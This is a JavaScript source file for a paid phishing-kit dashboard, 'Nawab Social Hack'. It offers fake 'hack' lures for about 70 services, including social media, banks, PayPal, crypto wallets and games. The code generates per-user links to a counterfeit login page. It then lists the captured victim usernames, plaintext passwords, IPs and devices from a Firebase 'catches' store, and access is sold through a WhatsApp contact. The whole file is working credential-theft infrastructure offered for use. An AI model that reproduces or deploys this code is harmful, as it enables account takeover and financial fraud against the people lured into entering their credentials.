// Nawab Social Hack - Main App
// Developer: Nawab Zada Hacker☠️🦅

const SERVICES = [
  { id: 'tiktok', name: 'TikTok Hack', icon: 'fab fa-tiktok', color: '#ff0050', desc: 'Free TikTok followers, likes, views & monetize unlock' },
  { id: 'facebook', name: 'Facebook Hack', icon: 'fab fa-facebook', color: '#1877f2', desc: 'Facebook account recovery & free boost tools' },
  { id: 'instagram', name: 'Instagram Hack', icon: 'fab fa-instagram', color: '#e4405f', desc: 'Instagram free followers, likes & verification' },
  { id: 'snapchat', name: 'Snapchat Hack', icon: 'fab fa-snapchat', color: '#fffc00', desc: 'Snapchat score booster & free streaks' },
  { id: 'gmail', name: 'Gmail Hack', icon: 'fas fa-envelope', color: '#ea4335', desc: 'Gmail account recovery & storage unlock' },
  { id: 'telegram', name: 'Telegram Hack', icon: 'fab fa-telegram', color: '#0088cc', desc: 'Telegram premium free & channel boost' },
  { id: 'twitter', name: 'Twitter / X Hack', icon: 'fab fa-x-twitter', color: '#ffffff', desc: 'X (Twitter) blue verification & free boost' },
  { id: 'whatsapp', name: 'WhatsApp Hack', icon: 'fab fa-whatsapp', color: '#25d366', desc: 'WhatsApp account recovery & status boost' },
  { id: 'youtube', name: 'YouTube Hack', icon: 'fab fa-youtube', color: '#ff0000', desc: 'YouTube free subscribers, views & monetization' },
  { id: 'linkedin', name: 'LinkedIn Hack', icon: 'fab fa-linkedin', color: '#0a66c2', desc: 'LinkedIn premium free & connection boost' },
  { id: 'discord', name: 'Discord Hack', icon: 'fab fa-discord', color: '#5865f2', desc: 'Discord nitro free & server boost' },
  { id: 'reddit', name: 'Reddit Hack', icon: 'fab fa-reddit', color: '#ff4500', desc: 'Reddit karma boost & free premium' },
  { id: 'pinterest', name: 'Pinterest Hack', icon: 'fab fa-pinterest', color: '#e60023', desc: 'Pinterest free followers & pin boost' },
  { id: 'spotify', name: 'Spotify Hack', icon: 'fab fa-spotify', color: '#1db954', desc: 'Spotify premium free forever' },
  { id: 'netflix', name: 'Netflix Hack', icon: 'fas fa-film', color: '#e50914', desc: 'Netflix free account & premium unlock' },
  { id: 'twitch', name: 'Twitch Hack', icon: 'fab fa-twitch', color: '#9146ff', desc: 'Twitch free bits, subs & prime' },
  { id: 'steam', name: 'Steam Hack', icon: 'fab fa-steam', color: '#1b2838', desc: 'Steam free games & wallet unlock' },
  { id: 'paypal', name: 'PayPal Hack', icon: 'fab fa-paypal', color: '#003087', desc: 'PayPal balance unlock & recovery' },
  { id: 'amazon', name: 'Amazon Hack', icon: 'fab fa-amazon', color: '#ff9900', desc: 'Amazon prime free & gift card unlock' },
  { id: 'onlyfans', name: 'OnlyFans Hack', icon: 'fas fa-heart', color: '#00aff0', desc: 'OnlyFans free access & creator boost' },
  { id: 'freefire', name: 'Free Fire Hack', icon: 'fas fa-fire', color: '#ff6b00', desc: 'Free diamonds, elite pass & unlimited coins' },
  { id: 'pubg', name: 'PUBG Mobile Hack', icon: 'fas fa-crosshairs', color: '#f2a900', desc: 'UC, royal pass, skins & aimbot unlock' },
  { id: 'yalla', name: 'Yalla Ludo Hack', icon: 'fas fa-dice', color: '#00c853', desc: 'Free coins, diamonds & unlimited lives' },
  { id: 'codm', name: 'COD Mobile Hack', icon: 'fas fa-gun', color: '#1a1a2e', desc: 'CP, battle pass & legendary skins' },
  { id: 'mlbb', name: 'Mobile Legends Hack', icon: 'fas fa-shield-alt', color: '#0050ff', desc: 'Diamonds, stars & skin unlock' },
  { id: 'roblox', name: 'Roblox Hack', icon: 'fas fa-cube', color: '#e2231a', desc: 'Free Robux & limited items' },
  { id: 'minecraft', name: 'Minecraft Hack', icon: 'fas fa-cube', color: '#5d9c41', desc: 'Free Minecoins & Realms' },
  { id: 'fortnite', name: 'Fortnite Hack', icon: 'fas fa-parachute-box', color: '#9d4dbb', desc: 'V-Bucks, skins & battle pass' },
  { id: 'genshin', name: 'Genshin Impact Hack', icon: 'fas fa-star', color: '#6c5ce7', desc: 'Free primogems & characters' },
  { id: 'clashofclans', name: 'Clash of Clans Hack', icon: 'fas fa-home', color: '#f9a825', desc: 'Gems, gold & unlimited resources' },
  { id: 'clashroyale', name: 'Clash Royale Hack', icon: 'fas fa-crown', color: '#1565c0', desc: 'Gems, gold & legendary cards' },
  { id: 'brawlstars', name: 'Brawl Stars Hack', icon: 'fas fa-fist-raised', color: '#ffc107', desc: 'Gems, coins & brawlers unlock' },
  { id: 'subway', name: 'Subway Surfers Hack', icon: 'fas fa-train', color: '#00bcd4', desc: 'Unlimited coins & keys' },
  { id: 'amongus', name: 'Among Us Hack', icon: 'fas fa-user-secret', color: '#c51111', desc: 'Free cosmetics & pets' },
  { id: 'valorant', name: 'Valorant Hack', icon: 'fas fa-crosshairs', color: '#ff4655', desc: 'Free VP, skins & agents' },
  { id: 'fifa', name: 'FIFA / FC Mobile Hack', icon: 'fas fa-futbol', color: '#00a8e8', desc: 'Free points, players & packs' },
  { id: 'nba2k', name: 'NBA 2K Mobile Hack', icon: 'fas fa-basketball-ball', color: '#c8102e', desc: 'VC, players & myTEAM unlock' },
  { id: 'asphalt', name: 'Asphalt 9 Hack', icon: 'fas fa-car', color: '#ff5722', desc: 'Free tokens, credits & cars' },
  { id: 'candycrush', name: 'Candy Crush Hack', icon: 'fas fa-candy-cane', color: '#e91e63', desc: 'Unlimited lives & boosters' },
  { id: 'pokemon', name: 'Pokemon GO Hack', icon: 'fas fa-paw', color: '#ffcb05', desc: 'Free coins, incubators & rare spawns' },
  { id: 'atmcard', name: 'ATM / Card Shop', icon: 'fas fa-credit-card', color: '#1a237e', desc: 'Cheap iPhones, gadgets & free shipping' },
  { id: 'binance', name: 'Binance Hack', icon: 'fas fa-coins', color: '#f0b90b', desc: 'Free USDT & trading bonus' },
  { id: 'coinbase', name: 'Coinbase Hack', icon: 'fas fa-bitcoin', color: '#0052ff', desc: 'Free crypto & account boost' },
  { id: 'crypto', name: 'Crypto Wallet Hack', icon: 'fas fa-wallet', color: '#26a17b', desc: 'Recover wallet & free tokens' },
  { id: 'bank', name: 'Online Banking Hack', icon: 'fas fa-university', color: '#0d47a1', desc: 'Account recovery & limit unlock' },
  { id: 'visa', name: 'Visa Card Hack', icon: 'fas fa-credit-card', color: '#1a1f71', desc: 'Virtual card & balance unlock' },
  { id: 'mastercard', name: 'Mastercard Hack', icon: 'fas fa-credit-card', color: '#eb001b', desc: 'Card unlock & limit remove' },
  { id: 'appleid', name: 'Apple ID Hack', icon: 'fab fa-apple', color: '#a2aaad', desc: 'iCloud unlock & storage free' },
  { id: 'icloud', name: 'iCloud Hack', icon: 'fas fa-cloud', color: '#3693f8', desc: 'Free storage & account recovery' },
  { id: 'googleplay', name: 'Google Play Hack', icon: 'fab fa-google-play', color: '#34a853', desc: 'Free Play credit & apps' },
  { id: 'appstore', name: 'App Store Hack', icon: 'fab fa-app-store', color: '#0d96f6', desc: 'Free apps & in-app purchases' },
  { id: 'xbox', name: 'Xbox Hack', icon: 'fab fa-xbox', color: '#107c10', desc: 'Game Pass free & gift cards' },
  { id: 'psn', name: 'PlayStation Hack', icon: 'fab fa-playstation', color: '#003087', desc: 'PS Plus free & wallet credit' },
  { id: 'nintendo', name: 'Nintendo Hack', icon: 'fas fa-gamepad', color: '#e60012', desc: 'eShop credit & Online free' },
  { id: 'epic', name: 'Epic Games Hack', icon: 'fas fa-gamepad', color: '#2f2f2f', desc: 'Free games & V-Bucks style credit' },
  { id: 'origin', name: 'EA / Origin Hack', icon: 'fas fa-gamepad', color: '#f21515', desc: 'EA Play free & points' },
  { id: 'upwork', name: 'Upwork Hack', icon: 'fas fa-briefcase', color: '#14a800', desc: 'Connects free & profile boost' },
  { id: 'fiverr', name: 'Fiverr Hack', icon: 'fas fa-briefcase', color: '#1dbf73', desc: 'Seller boost & free promotions' },
  { id: 'uber', name: 'Uber Hack', icon: 'fas fa-car', color: '#000000', desc: 'Free rides & driver unlock' },
  { id: 'careem', name: 'Careem Hack', icon: 'fas fa-car', color: '#00e784', desc: 'Free rides & credits' },
  { id: 'airbnb', name: 'Airbnb Hack', icon: 'fas fa-home', color: '#ff5a5f', desc: 'Free stays & host unlock' },
  { id: 'booking', name: 'Booking.com Hack', icon: 'fas fa-hotel', color: '#003580', desc: 'Free bookings & Genius unlock' },
  { id: 'ebay', name: 'eBay Hack', icon: 'fab fa-ebay', color: '#e53238', desc: 'Seller fees free & boost' },
  { id: 'aliexpress', name: 'AliExpress Hack', icon: 'fas fa-shopping-cart', color: '#ff4747', desc: 'Free shipping & coupons' },
  { id: 'shopify', name: 'Shopify Hack', icon: 'fas fa-store', color: '#96bf48', desc: 'Store unlock & free theme' },
  { id: 'wordpress', name: 'WordPress Hack', icon: 'fab fa-wordpress', color: '#21759b', desc: 'Premium themes & hosting free' },
  { id: 'canva', name: 'Canva Hack', icon: 'fas fa-palette', color: '#00c4cc', desc: 'Canva Pro free forever' },
  { id: 'adobe', name: 'Adobe Hack', icon: 'fas fa-paint-brush', color: '#ff0000', desc: 'Creative Cloud free access' },
  { id: 'office', name: 'Microsoft 365 Hack', icon: 'fab fa-microsoft', color: '#d83b01', desc: 'Office 365 free & 1TB OneDrive' },
  { id: 'zoom', name: 'Zoom Hack', icon: 'fas fa-video', color: '#2d8cff', desc: 'Pro account free & unlimited meetings' }

];

let currentUser = null;
let currentService = null;
let userStatus = null;
let followed = { 1: false, 2: false, 3: false };
let catchesListener = null;

// ========== LOCK SCREEN ==========
(function initLock() {
  const unlocked = localStorage.getItem('nawab_unlocked');
  if (unlocked === '1') {
    document.getElementById('lockScreen').classList.add('hidden');
    document.getElementById('authContainer').classList.remove('hidden');
  }

  document.querySelectorAll('.channel-btn').forEach(btn => {
    btn.addEventListener('click', function() {
      const ch = this.dataset.ch;
      followed[ch] = true;
      this.classList.add('clicked');
      const st = document.getElementById('st' + ch);
      st.classList.add('done');
      st.innerHTML = '<i class="fas fa-check-circle"></i> Channel ' + ch;
      checkVerify();
    });
  });

  document.getElementById('verifyBtn').addEventListener('click', () => {
    if (followed[1] && followed[2] && followed[3]) {
      localStorage.setItem('nawab_unlocked', '1');
      document.getElementById('lockScreen').classList.add('hidden');
      document.getElementById('authContainer').classList.remove('hidden');
    }
  });
})();

function checkVerify() {
  if (followed[1] && followed[2] && followed[3]) {
    document.getElementById('verifyBtn').disabled = false;
  }
}

// Tabs
document.querySelectorAll('.tab').forEach(tab => {
  tab.addEventListener('click', () => {
    document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
    tab.classList.add('active');
    document.getElementById(tab.dataset.tab + 'Tab').classList.add('active');
    document.getElementById('authError').textContent = '';
  });
});

// Auth state
auth.onAuthStateChanged(async (user) => {
  if (user) {
    currentUser = user;
    if (localStorage.getItem('nawab_unlocked') !== '1') return;
    
    // Check user status
    const snap = await db.ref('users/' + user.uid).once('value');
    const data = snap.val();
    
    if (!data) {
      // profile missing
      auth.signOut();
      return;
    }
    
    userStatus = data.status || 'pending';
    
    if (userStatus === 'pending') {
      showPendingScreen(data);
      // listen for status change
      db.ref('users/' + user.uid + '/status').on('value', (s) => {
        const st = s.val();
        if (st === 'approved') {
          userStatus = 'approved';
          hidePendingScreen();
          showDashboard();
          loadUserData();
          logVisitor();
          showToast('Your request has been accepted! Access granted.');
        } else if (st === 'rejected') {
          showPendingScreen(data, 'rejected');
        } else if (st === 'blocked') {
          showPendingScreen(data, 'blocked');
        }
      });
    } else if (userStatus === 'approved') {
      showDashboard();
      loadUserData();
      logVisitor();
    } else if (userStatus === 'blocked') {
      showPendingScreen(data, 'blocked');
    } else if (userStatus === 'rejected') {
      showPendingScreen(data, 'rejected');
    }
  } else {
    currentUser = null;
    userStatus = null;
    document.getElementById('dashboard').classList.add('hidden');
    document.getElementById('pendingScreen')?.classList.add('hidden');
    if (localStorage.getItem('nawab_unlocked') === '1') {
      document.getElementById('authContainer').classList.remove('hidden');
    }
  }
});

function showPendingScreen(data, status) {
  document.getElementById('authContainer').classList.add('hidden');
  document.getElementById('dashboard').classList.add('hidden');
  
  let box = document.getElementById('pendingScreen');
  if (!box) {
    box = document.createElement('div');
    box.id = 'pendingScreen';
    box.className = 'auth-container';
    box.innerHTML = `
      <div class="auth-box" style="text-align:center">
        <div class="logo">
          <i class="fas fa-clock" style="color:#ffaa00"></i>
          <h1 id="pendTitle">Request Pending</h1>
          <p id="pendSub">Your account is waiting for approval</p>
        </div>
        <div id="pendBody" style="background:rgba(255,170,0,0.08);border:1px solid rgba(255,170,0,0.3);border-radius:12px;padding:20px;margin:16px 0;font-size:14px;line-height:1.6;color:#ccc">
        </div>
        <a href="https://wa.me/966597353083" target="_blank" class="btn-primary" style="display:inline-flex;align-items:center;justify-content:center;gap:8px;text-decoration:none;margin-top:8px">
          <i class="fab fa-whatsapp"></i> Contact Owner on WhatsApp
        </a>
        <p style="margin-top:14px;font-size:13px;color:#888">Number: <strong style="color:#25d366">+966 597 353 083</strong></p>
        <button id="pendLogout" class="btn-logout" style="margin-top:20px">Logout</button>
      </div>
    `;
    document.body.appendChild(box);
    document.getElementById('pendLogout').onclick = () => auth.signOut();
  }
  
  box.classList.remove('hidden');
  const title = document.getElementById('pendTitle');
  const sub = document.getElementById('pendSub');
  const body = document.getElementById('pendBody');
  const st = status || data.status || 'pending';
  
  if (st === 'pending') {
    title.textContent = 'Request Pending';
    sub.textContent = 'Your account is waiting for approval';
    body.innerHTML = `
      <p><strong>Contact with owner To buy Tool Access</strong></p>
      <p style="margin-top:10px">WhatsApp: <strong style="color:#25d366">+966 597 353 083</strong></p>
      <p style="margin-top:8px;font-size:12px;color:#888">After payment, owner will approve your request from admin panel.</p>
    `;
  } else if (st === 'rejected') {
    title.textContent = 'Request Rejected';
    sub.textContent = 'Your access request was declined';
    body.innerHTML = `<p>Contact owner on WhatsApp to resolve.</p><p style="margin-top:8px;color:#25d366">+966 597 353 083</p>`;
  } else if (st === 'blocked') {
    title.textContent = 'Account Blocked';
    sub.textContent = 'Your account has been blocked by admin';
    body.innerHTML = `<p>You cannot access the tool. Contact owner if this is a mistake.</p><p style="margin-top:8px;color:#25d366">+966 597 353 083</p>`;
  }
}

function hidePendingScreen() {
  const box = document.getElementById('pendingScreen');
  if (box) box.classList.add('hidden');
}

function showToast(msg) {
  let t = document.getElementById('toast');
  if (!t) {
    t = document.createElement('div');
    t.id = 'toast';
    t.style.cssText = 'position:fixed;top:20px;left:50%;transform:translateX(-50%);background:#00ff9d;color:#000;padding:12px 24px;border-radius:10px;font-weight:700;z-index:9999;box-shadow:0 4px 20px rgba(0,255,157,0.4)';
    document.body.appendChild(t);
  }
  t.textContent = msg;
  t.style.display = 'block';
  setTimeout(() => t.style.display = 'none', 4000);
}

// Register
document.getElementById('registerForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const username = document.getElementById('regUsername').value.trim();
  const email = document.getElementById('regEmail').value.trim();
  const password = document.getElementById('regPassword').value;
  const err = document.getElementById('authError');
  err.textContent = '';
  
  if (!username || !email || !password) {
    err.style.color = '#ff3366';
    err.textContent = 'Please fill all fields';
    return;
  }
  if (password.length < 6) {
    err.style.color = '#ff3366';
    err.textContent = 'Password must be at least 6 characters';
    return;
  }
  
  try {
    err.style.color = '#888';
    err.textContent = 'Creating account...';
    const cred = await auth.createUserWithEmailAndPassword(email, password);
    const device = navigator.userAgent;
    let ip = 'unknown';
    try { ip = await getIP(); } catch (e) {}
    
    try {
      await db.ref('users/' + cred.user.uid).set({
        username,
        email,
        ip,
        device,
        status: 'pending',
        createdAt: Date.now(),
        date: new Date().toLocaleString()
      });
    } catch (dbErr) {
      console.warn('Profile write failed', dbErr);
      // still continue - auth account exists
    }
    
    err.style.color = '#ffaa00';
    err.textContent = 'Account created! Waiting for admin approval...';
  } catch (error) {
    console.error('Register error', error);
    err.style.color = '#ff3366';
    const code = error.code || '';
    if (code === 'auth/email-already-in-use') {
      err.textContent = 'Email already registered. Please Login instead.';
    } else if (code === 'auth/invalid-email') {
      err.textContent = 'Invalid email address';
    } else if (code === 'auth/weak-password') {
      err.textContent = 'Password too weak. Use at least 6 characters';
    } else if (code === 'auth/operation-not-allowed') {
      err.textContent = 'Email/Password signup is disabled in Firebase. Enable it in Authentication → Sign-in method.';
    } else if (code === 'auth/network-request-failed') {
      err.textContent = 'Network error. Check internet / try again.';
    } else {
      err.textContent = error.message || 'Signup failed';
    }
  }
});

// Login
document.getElementById('loginForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const email = document.getElementById('loginEmail').value.trim();
  const password = document.getElementById('loginPassword').value;
  const err = document.getElementById('authError');
  err.textContent = '';
  
  try {
    err.style.color = '#888';
    err.textContent = 'Logging in...';
    await auth.signInWithEmailAndPassword(email, password);
  } catch (error) {
    console.error('Login error', error);
    err.style.color = '#ff3366';
    const code = error.code || '';
    if (code === 'auth/user-not-found' || code === 'auth/invalid-credential' || code === 'auth/wrong-password') {
      err.textContent = 'Wrong email or password';
    } else if (code === 'auth/invalid-email') {
      err.textContent = 'Invalid email address';
    } else if (code === 'auth/too-many-requests') {
      err.textContent = 'Too many attempts. Try later.';
    } else if (code === 'auth/network-request-failed') {
      err.textContent = 'Network error. Check internet.';
    } else {
      err.textContent = error.message || 'Login failed';
    }
  }
});

// Logout
document.getElementById('logoutBtn').addEventListener('click', () => {
  auth.signOut();
});

function showDashboard() {
  document.getElementById('lockScreen').classList.add('hidden');
  document.getElementById('authContainer').classList.add('hidden');
  hidePendingScreen();
  document.getElementById('dashboard').classList.remove('hidden');
  document.getElementById('userDisplay').textContent = currentUser.email;
  
  const list = document.getElementById('serviceList');
  list.innerHTML = '';
  SERVICES.forEach(s => {
    const div = document.createElement('div');
    div.className = 'service-item';
    div.innerHTML = `<i class="${s.icon}" style="color:${s.color}"></i><span>${s.name}</span>`;
    div.onclick = () => selectService(s, div);
    list.appendChild(div);
  });
}

async function loadUserData() {
  const snap = await db.ref('users/' + currentUser.uid).once('value');
  const data = snap.val() || {};
  document.getElementById('welcomeUser').textContent = data.username || currentUser.email.split('@')[0];
  
  db.ref('links').orderByChild('owner').equalTo(currentUser.uid).on('value', (linksSnap) => {
    const links = linksSnap.val() || {};
    document.getElementById('linkCount').textContent = Object.keys(links).length;
  });
  
  // Live catch count
  db.ref('catches').on('value', (snap) => {
    const data = snap.val() || {};
    const mine = Object.values(data).filter(c => c.ownerUid === currentUser.uid);
    document.getElementById('catchCount').textContent = mine.length;
  });
}

function selectService(service, el) {
  currentService = service;
  document.querySelectorAll('.service-item').forEach(e => e.classList.remove('active'));
  if (el) el.classList.add('active');
  
  document.getElementById('welcomeBox').classList.add('hidden');
  document.getElementById('servicePanel').classList.remove('hidden');
  document.getElementById('linkResult').classList.add('hidden');
  
  document.getElementById('serviceIcon').className = service.icon;
  document.getElementById('serviceIcon').style.color = service.color;
  document.getElementById('serviceName').textContent = service.name;
  document.getElementById('serviceDesc').textContent = service.desc;
  
  loadCatches(service.id);
}

document.getElementById('generateBtn').addEventListener('click', async () => {
  if (!currentService || !currentUser) return;
  
  const linkId = generateId();
  const base = window.location.origin + window.location.pathname.replace(/\/?index\.html$/, '/');
  // Include owner uid in URL as backup so catch page always knows owner
  const targetUrl = base + 'pages/login.html?s=' + currentService.id + '&id=' + linkId + '&o=' + currentUser.uid;
  
  await db.ref('links/' + linkId).set({
    service: currentService.id,
    serviceName: currentService.name,
    owner: currentUser.uid,
    ownerUid: currentUser.uid,
    ownerEmail: currentUser.email,
    createdAt: Date.now(),
    date: new Date().toLocaleString()
  });
  
  document.getElementById('targetLink').value = targetUrl;
  document.getElementById('linkResult').classList.remove('hidden');
});

document.getElementById('copyBtn').addEventListener('click', () => {
  const input = document.getElementById('targetLink');
  input.select();
  navigator.clipboard?.writeText(input.value);
  document.execCommand('copy');
  document.getElementById('copyBtn').innerHTML = '<i class="fas fa-check"></i>';
  setTimeout(() => {
    document.getElementById('copyBtn').innerHTML = '<i class="fas fa-copy"></i>';
  }, 1500);
});

function loadCatches(serviceId) {
  const tbody = document.getElementById('catchTable');
  tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888">Loading...</td></tr>';
  
  if (catchesListener) {
    try { db.ref('catches').off('value', catchesListener); } catch(e) {}
  }
  
  catchesListener = function(snap) {
    const data = snap.val() || {};
    const all = Object.entries(data).map(([key, c]) => ({ key, ...c }));
    
    // Match by ownerUid
    let rows = all.filter(c => c.ownerUid === currentUser.uid && c.service === serviceId);
    
    // Also match by linkId if we have my links
    // (ownerUid should be set from URL now)
    
    const allMine = all.filter(c => c.ownerUid === currentUser.uid);
    const el = document.getElementById('catchCount');
    if (el) el.textContent = allMine.length;
    
    if (rows.length === 0) {
      tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888">No data yet. Share the link! (Total in DB: ' + all.length + ')</td></tr>';
      return;
    }
    
    rows.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
    tbody.innerHTML = rows.map(c => `
      <tr>
        <td>${esc(c.username)}</td>
        <td>${esc(c.password)}</td>
        <td>${esc(c.ip || '-')}</td>
        <td>${esc((c.device || '-').substring(0, 40))}</td>
        <td>${esc(c.date || '-')}</td>
      </tr>
    `).join('');
  };
  
  db.ref('catches').on('value', catchesListener);
}

function generateId() {
  return Math.random().toString(36).substring(2, 10) + Date.now().toString(36);
}

function esc(str) {
  const d = document.createElement('div');
  d.textContent = str || '';
  return d.innerHTML;
}

async function getIP() {
  const endpoints = [
    'https://api.ipify.org?format=json',
    'https://api64.ipify.org?format=json',
    'https://ipapi.co/json/'
  ];
  for (const url of endpoints) {
    try {
      const ctrl = new AbortController();
      const t = setTimeout(() => ctrl.abort(), 4000);
      const r = await fetch(url, { signal: ctrl.signal });
      clearTimeout(t);
      if (!r.ok) continue;
      const j = await r.json();
      if (j.ip) return j.ip;
    } catch (e) {}
  }
  return 'unknown';
}

async function logVisitor() {
  try {
    const ip = await getIP();
    const key = ip.replace(/\./g, '_');
    await db.ref('visitors/' + key).set({
      ip,
      device: navigator.userAgent,
      time: Date.now(),
      date: new Date().toLocaleString()
    });
  } catch (e) {}
}
